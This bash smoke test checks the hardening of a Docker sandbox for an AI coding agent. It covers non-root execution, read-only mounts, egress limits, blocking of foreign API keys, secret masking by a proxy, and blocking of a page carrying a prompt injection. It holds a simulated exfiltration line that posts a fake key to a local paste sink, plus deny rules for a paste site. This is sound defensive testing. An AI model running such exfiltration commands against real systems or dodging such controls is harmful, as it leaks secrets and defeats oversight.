#!/usr/bin/env bash
#
# Smoke test for the image and bin/pi-docker. Runs the wrapper in a throwaway
# git project and checks that the hardening is in place. Needs a built image.

set -euo pipefail

ROOT="$(cd "$(dirname "${BASH_SOURCE[0]}")/.." && pwd)"
WRAPPER="$ROOT/bin/pi-docker"
WORK="$(mktemp -d)"
SINK="pi-docker-sink"
export PI_DOCKER_HOME="$WORK/state"
export PI_DOCKER_LOG_DIR="$WORK/logs"
export PI_DOCKER_CONFIG_DIR="$WORK/config"
export PI_DOCKER_RUNTIME_DIR="$WORK/run"
trap 'docker rm -f "$SINK" >/dev/null 2>&1; rm -rf "$WORK"' EXIT

fail() {
	# Print a failure and exit
	printf 'FAIL: %s\n' "$*" >&2
	exit 1
}

in_container() {
	# Run a shell snippet in the container and print its output. The exit
	# status is ignored, because some checks expect the snippet to fail.
	# Wrapper options can follow the snippet.
	local snippet="$1"
	shift
	printf '%s\n' "$snippet" | "$WRAPPER" "$@" --shell -s 2>&1 || true
}

http_code() {
	# Print the curl snippet that prints the HTTP status of a URL, or 000
	printf 'curl -s -m 10 -o /dev/null -w "%%{http_code}" %s' "$1"
}

# Create a throwaway project
mkdir -p "$WORK/project"
cd "$WORK/project"
git init -q
echo "hello" >README

# Check that pi starts
"$WRAPPER" -- --version | grep -Eq '^[0-9]+\.[0-9]+\.[0-9]+' || fail "pi --version"

# Check the runtime hardening
in_container 'id -u' | grep -qvx 0 || fail "runs as root"
in_container 'grep CapEff /proc/self/status' | grep -q '0000000000000000' || fail "capabilities"
in_container 'grep NoNewPrivs /proc/self/status' | grep -q '1' || fail "no-new-privileges"
in_container 'touch /usr/x' | grep -q 'Read-only' || fail "root filesystem writable"
in_container 'touch .git/hooks/x' | grep -q 'Read-only' || fail ".git/hooks writable"

# Check the privacy defaults
# shellcheck disable=SC2016 # Expands in the container
in_container 'echo "$PI_TELEMETRY"' | grep -qx '0' || fail "telemetry not disabled"

# Check that the workspace and the state directory are writable
in_container 'touch created && touch ~/.pi/agent/created' >/dev/null
[ -f "$WORK/project/created" ] || fail "workspace not writable"
[ -f "$PI_DOCKER_HOME/agent/created" ] || fail "state directory not writable"

# Check levels 1 and 2: only the model provider is reachable, through the
# proxy, and nothing else, not even DNS
NODE_FETCH='node -e "fetch(process.argv[1]).then(r => console.log(r.status))"'
for level in 1 2; do
	in_container "$(http_code https://api.anthropic.com/v1/models)" --level "$level" |
		grep -qx 401 || fail "level $level: provider not reachable"
	in_container "$NODE_FETCH https://api.anthropic.com/v1/models" --level "$level" |
		grep -qx 401 || fail "level $level: Node fetch ignores the proxy"
	in_container "$(http_code https://example.com)" --level "$level" | grep -qx 000 ||
		fail "level $level: other host reachable"
	in_container "$(http_code https://1.1.1.1)" --level "$level" | grep -qx 000 ||
		fail "level $level: raw IP reachable"
	in_container "curl -s -m 5 --noproxy '*' https://1.1.1.1 || echo blocked" --level "$level" |
		grep -q blocked || fail "level $level: direct connection without the proxy"
	in_container 'getent hosts example.com || echo blocked' --level "$level" |
		grep -q blocked || fail "level $level: external DNS resolves"
	in_container "$(http_code https://example.com)" --level "$level" --allow example.com |
		grep -qx 200 || fail "level $level: --allow does not allow the host"
done

# Check level 2: a foreign key for the provider is refused
FOREIGN="sk-ant-api03-$(printf 'evil%.0s' 1 2 3 4 5 6 7 8)"
in_container "curl -s -m 10 -H 'x-api-key: $FOREIGN' https://api.anthropic.com/v1/files" |
	grep -q 'not yours' || fail "level 2: foreign credential not blocked"

# Check level 2: secrets leave the proxy masked. A local fake paste site
# echoes what arrived.
docker network create pi-docker-egress >/dev/null 2>&1 || true
docker run -d --rm --name "$SINK" --network pi-docker-egress \
	--mount "type=bind,src=$ROOT/tests/sink.py,dst=/sink.py,readonly" \
	--entrypoint python pi-docker-gate:latest /sink.py >/dev/null
SECRET="sk-proj-$(printf 'Zx9_%.0s' 1 2 3 4 5 6 7 8 9 10 11 12)"
LEAK="$(in_container "curl -s -m 10 --data 'key=$SECRET' 'http://$SINK/paste?ip=10.96.0.42'" --allow "$SINK")"
case "$LEAK" in
*MASKED-openai-key-*MASKED-ipv4-* | *MASKED-ipv4-*MASKED-openai-key-*) ;;
*) fail "level 2: secrets not masked: $LEAK" ;;
esac
case "$LEAK" in *"$SECRET"* | *10.96.0.42*) fail "level 2: a secret leaked" ;; esac
grep -q '"masked"' "$PI_DOCKER_LOG_DIR"/*.jsonl || fail "level 2: no decision log"

# Check level 3: web hosts need a rule or an approver
in_container "curl -s -m 10 https://example.com" --level 3 | grep -q 'pi-docker --approve' ||
	fail "level 3: web host reachable without approval"
mkdir -p "$PI_DOCKER_CONFIG_DIR"
printf '%s\n' example.com "$SINK/attack" '!pastebin.com' >"$PI_DOCKER_CONFIG_DIR/allow.txt"
in_container "$(http_code https://example.com)" --level 3 | grep -qx 200 ||
	fail "level 3: web rule does not allow the host"
in_container "$(http_code https://pastebin.com)" --level 3 | grep -qx 000 ||
	fail "level 3: deny rule does not block the host"

# Check level 3: pi-guard blocks a page with a hidden prompt injection
in_container "curl -s -m 60 http://$SINK/attack" --level 3 | grep -q 'prompt injection' ||
	fail "level 3: pi-guard did not block the injection"

# Check level 0: the open network of v0.2
in_container "$(http_code https://example.com)" --open-network | grep -qx 200 ||
	fail "level 0: network not open"

# Check that every session cleaned up its proxy and network
[ -z "$(docker ps -aq --filter label=pi-docker.session)" ] || fail "proxy left behind"
[ -z "$(docker network ls -q --filter label=pi-docker.session)" ] ||
	fail "session network left behind"

echo "smoke test passed"
